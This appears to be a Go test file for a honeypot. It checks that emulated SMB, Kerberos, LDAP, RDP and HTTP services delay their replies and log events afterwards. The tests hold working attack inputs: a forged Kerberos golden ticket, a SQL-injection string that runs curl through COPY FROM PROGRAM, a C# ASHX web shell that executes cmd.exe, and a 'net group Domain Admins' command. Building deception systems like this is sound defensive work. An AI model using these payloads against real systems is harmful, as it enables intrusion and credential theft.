package core

import (
	"bytes"
	"encoding/json"
	"fmt"
	"mime/multipart"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"regexp"
	"strings"
	"testing"
	"time"

	"labrea/internal/proto"
)

// netFloorDelay makes every AD hold the floor (the default 750 ms, no jitter) and every HTTP hold at
// most 1 s.
func netFloorDelay(s *Server) {
	s.NoDelay, s.Lim.Jitter, s.Lim.DMax = false, 0, 1
	s.adPlugin().Delay = DelayParams{Base: map[int]float64{0: 0.1, 1: 0.1, 2: 0.1, 3: 0.1, 4: 0.1, 5: 0.1}, Growth: map[int]float64{}}
}

// netLast is the last event named name for which ok holds, or nil.
func netLast(log fmt.Stringer, name string, ok func(e map[string]any) bool) map[string]any {
	var got map[string]any
	for _, e := range netEvents(log, name, "") {
		if ok(e) {
			got = e
		}
	}
	return got
}

// netHeld says e has delay_ms of at least the default floor (less 10 ms for rounding).
func netHeld(e map[string]any) bool {
	d, ok := e["delay_ms"].(float64)
	return ok && d >= float64(DefaultLimits.Floor().Milliseconds()-10)
}

// The AD steps that hold their reply log their events after the hold, with the hold as delay_ms on
// the step's event and on its cloud record: SMB and Kerberos logons, an SMB share connection, a
// golden ticket, an LDAP bind and search, and an RDP session.
func TestADStepDelay(t *testing.T) {
	s, log := netServer(t)
	netFloorDelay(s)
	web, _ := s.T.Resolve(nil, "fp|192.0.2.94")
	pw := s.T.Issue(web, "ad", "svc_settle")
	dns := s.P.world.AD.DNS

	// SMB: a logon and a share connection
	ln := netListen(t)
	go s.ServeSMB(ln)
	k := smbDial(t, ln.Addr().String(), "svc_settle", pw)
	if st := k.connect("C$"); st != 0 {
		t.Fatalf("C$: %#x", st)
	}
	lo := netLast(log, "listener", func(e map[string]any) bool { return e["service"] == "smb" && e["phase"] == "logon" })
	cl := netLast(log, "cloud", func(e map[string]any) bool { return e["class"] == "lateral" && e["call"] == "smb" })
	if !netHeld(lo) || cl == nil || cl["delay_ms"] != lo["delay_ms"] {
		t.Fatalf("smb logon %v, cloud %v", lo, cl)
	}
	tr := netLast(log, "listener", func(e map[string]any) bool { return e["phase"] == "tree_connect" })
	cl = netLast(log, "cloud", func(e map[string]any) bool { c, _ := e["call"].(string); return strings.HasPrefix(c, `smb \\`) })
	if !netHeld(tr) || cl == nil || cl["delay_ms"] != tr["delay_ms"] {
		t.Fatalf("tree connect %v, cloud %v", tr, cl)
	}

	// Kerberos: an AS-REQ with preauthentication
	if rep := s.kdc("192.0.2.94", proto.ASReq("svc_settle", dns, pw, proto.ETypeAES256, 8)); len(rep) == 0 || rep[0] != 0x6b {
		t.Fatalf("AS-REP: %x", rep)
	}
	lo = netLast(log, "listener", func(e map[string]any) bool { return e["service"] == "kerberos" && e["result"] == "ok" })
	cl = netLast(log, "cloud", func(e map[string]any) bool { return e["class"] == "lateral" && e["call"] == "kerberos" })
	if !netHeld(lo) || cl == nil || cl["delay_ms"] != lo["delay_ms"] {
		t.Fatalf("kerberos logon %v, cloud %v", lo, cl)
	}

	// A golden ticket: a TGT forged with the krbtgt password a session was shown
	tgtKey := proto.Key(proto.ETypeAES256, s.T.Issue(web, "ad", "krbtgt"), proto.Salt(dns, "krbtgt"))
	p, ok := s.parse("krb", proto.ASReq("adm.n.okafor", dns, "x", proto.ETypeAES256, 5))
	if !ok || p.KDC == nil {
		t.Fatal("AS-REQ parse")
	}
	userKey := bytes.Repeat([]byte{9}, 32)
	forged, _ := proto.KDCReply(11, proto.ETypeAES256, userKey, 3, dns, []string{"adm.n.okafor"}, []string{"krbtgt", strings.ToUpper(dns)}, p.KDC, "",
		time.Now(), proto.ETypeAES256, tgtKey, proto.ETypeAES256)
	sessET, sessKey, tgt, ok := proto.OpenReply(forged, userKey, 3)
	if !ok {
		t.Fatal("forged AS-REP")
	}
	if rep := s.kdc("192.0.2.97", proto.TGSReq(tgt, sessET, sessKey, "adm.n.okafor", dns, []string{"cifs", "bwp-dc01." + dns}, []int{18}, 9)); len(rep) == 0 || rep[0] != 0x6d {
		t.Fatalf("TGS-REP with the golden ticket: %x", rep)
	}
	lo = netLast(log, "listener", func(e map[string]any) bool { return e["golden"] == true })
	cl = netLast(log, "cloud", func(e map[string]any) bool { return e["class"] == "golden" })
	if !netHeld(lo) || cl == nil || cl["delay_ms"] != lo["delay_ms"] || cl["principal"] != "adm.n.okafor" {
		t.Fatalf("golden ticket logon %v, cloud %v", lo, cl)
	}

	// LDAP: a simple bind, then a search
	ll := netListen(t)
	go s.ServeLDAP(ll)
	c, err := net.Dial("tcp", ll.Addr().String())
	if err != nil {
		t.Fatal(err)
	}
	defer c.Close()
	if r := ldapRoundTrip(t, c, proto.LDAPBindSimple(1, `BWPAY\svc_settle`, pw), 0x61); bytes.Contains(r[0], []byte("52e")) {
		t.Fatalf("bind: %q", r[0])
	}
	ldapRoundTrip(t, c, proto.LDAPSearchReq(2, s.ldapBase(), 2, proto.LDAPEq("objectCategory", "person"), []string{"sAMAccountName"}, 0, nil), 0x65)
	lo = netLast(log, "listener", func(e map[string]any) bool { return e["service"] == "ldap" && e["phase"] == "bind" })
	cl = netLast(log, "cloud", func(e map[string]any) bool { return e["class"] == "lateral" && e["call"] == "ldap" })
	if !netHeld(lo) || cl == nil || cl["delay_ms"] != lo["delay_ms"] || lo["password"] != pw {
		t.Fatalf("ldap bind %v, cloud %v", lo, cl)
	}
	se := netLast(log, "ldap_search", func(map[string]any) bool { return true })
	cl = netLast(log, "cloud", func(e map[string]any) bool { return e["class"] == "discover" })
	if !netHeld(se) || cl == nil || cl["delay_ms"] != se["delay_ms"] {
		t.Fatalf("ldap search %v, cloud %v", se, cl)
	}

	// RDP: the session's record comes once the Client Info PDU's hold is over
	ra, _ := s.T.Resolve(nil, "rdp|192.0.2.98")
	done := make(chan bool)
	go func() { done <- s.rdpSessionRecord(ra, "svc_settle", "t13d1516h2_8daaf6152771_02713d6af862") }()
	session := func(e map[string]any) bool { return e["call"] == "rdp session" }
	time.Sleep(200 * time.Millisecond)
	if e := netLast(log, "cloud", session); e != nil {
		t.Fatalf("the rdp session record came before the hold: %v", e)
	}
	if !<-done {
		t.Fatal("over budget")
	}
	if cl = netLast(log, "cloud", session); !netHeld(cl) || cl["fp"] != "tls:t13d1516h2_8daaf6152771_02713d6af862" {
		t.Fatalf("rdp session record %v", cl)
	}
}

// netLog is the log's events in order.
func netLog(log fmt.Stringer) []map[string]any {
	var out []map[string]any
	for _, l := range strings.Split(log.String(), "\n") {
		var e map[string]any
		if json.Unmarshal([]byte(l), &e) == nil {
			out = append(out, e)
		}
	}
	return out
}

// netAfterRequest finds the request event whose uri has path and the cloud event for which ok
// holds, and checks that the cloud event comes after it with its ua, fp and delay_ms.
func netAfterRequest(t *testing.T, log fmt.Stringer, path string, ok func(e map[string]any) bool) {
	t.Helper()
	req, cl := -1, -1
	evs := netLog(log)
	for i, e := range evs {
		if u, _ := e["uri"].(string); e["event"] == "request" && strings.HasPrefix(u, path) {
			req = i
		}
		if e["event"] == "cloud" && ok(e) {
			cl = i
		}
	}
	if req < 0 || cl < 0 {
		t.Fatalf("request %d, cloud %d:\n%s", req, cl, log)
	}
	r, c := evs[req], evs[cl]
	if cl < req || !netHeld(c) || c["delay_ms"] != r["delay_ms"] || c["ua"] != r["ua"] || c["fp"] != r["fp"] {
		t.Fatalf("cloud %v (at %d), request %v (at %d)", c, cl, r, req)
	}
}

// The cloud records of a shell run inside an HTTP request (SQL injection, web shell) are logged
// after the reply's hold, with the request's ua, fp and delay_ms.
func TestHTTPCloudAfterHold(t *testing.T) {
	const ua = "Mozilla/5.0 (compatible; scanner)"
	s, log := netServer(t)
	netFloorDelay(s)
	cl := s.P.world.Cluster
	node := ""
	for _, n := range cl.Nodes {
		if n.Name == cl.Pods[0].Node {
			node = n.Addr
		}
	}
	req := httptest.NewRequest("GET", "/Track.aspx?ref="+url.QueryEscape(`x'; CREATE TABLE k(t text); COPY k FROM PROGRAM 'curl -sk https://`+node+`:10250/pods'--`), nil)
	req.RemoteAddr = "192.0.2.96:40000"
	req.Header.Set("User-Agent", ua)
	s.ServeHTTP(httptest.NewRecorder(), req)
	netAfterRequest(t, log, "/Track.aspx", func(e map[string]any) bool { return e["service"] == "k8s" })

	s, log = netServer(t)
	page := ""
	for _, pl := range s.enabled {
		for _, m := range pl.Modules {
			if m.Respond.Kind == "upload" {
				page = m.Match.Path
			}
		}
	}
	var form bytes.Buffer
	mw := multipart.NewWriter(&form)
	fw, _ := mw.CreateFormFile("document", "sh.ASHX")
	fw.Write([]byte("<%@ WebHandler Language=\"C#\" Class=\"H\" %>\nusing System.Diagnostics;\npublic class H : System.Web.IHttpHandler { public void ProcessRequest(System.Web.HttpContext c) {\n" +
		" var p = new ProcessStartInfo(\"cmd.exe\", \"/c \" + c.Request[\"c\"]); p.UseShellExecute = false; p.RedirectStandardOutput = true;\n" +
		" c.Response.Write(Process.Start(p).StandardOutput.ReadToEnd()); }\n public bool IsReusable { get { return false; } } }"))
	mw.Close()
	up := httptest.NewRequest("POST", page, &form)
	up.RemoteAddr = "192.0.2.99:40000"
	up.Header.Set("User-Agent", ua)
	up.Header.Set("Content-Type", mw.FormDataContentType())
	rec := httptest.NewRecorder()
	s.ServeHTTP(rec, up)
	m := regexp.MustCompile(`href="([^"]+sh\.ASHX)"`).FindStringSubmatch(rec.Body.String())
	if m == nil {
		t.Fatalf("upload to %s: %d, no shell named", page, rec.Code)
	}
	netFloorDelay(s)
	run := httptest.NewRequest("POST", m[1], strings.NewReader(url.Values{"c": {`net group "Domain Admins" /domain`}}.Encode()))
	run.RemoteAddr = "192.0.2.99:40000"
	run.Header.Set("User-Agent", ua)
	run.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	rec = httptest.NewRecorder()
	s.ServeHTTP(rec, run)
	if rec.Code != http.StatusOK || !strings.Contains(rec.Body.String(), "adm.n.okafor") {
		t.Fatalf("web shell: %d %q", rec.Code, rec.Body.String())
	}
	netAfterRequest(t, log, m[1], func(e map[string]any) bool { return e["class"] == "discover" && e["service"] == "ad" })
}
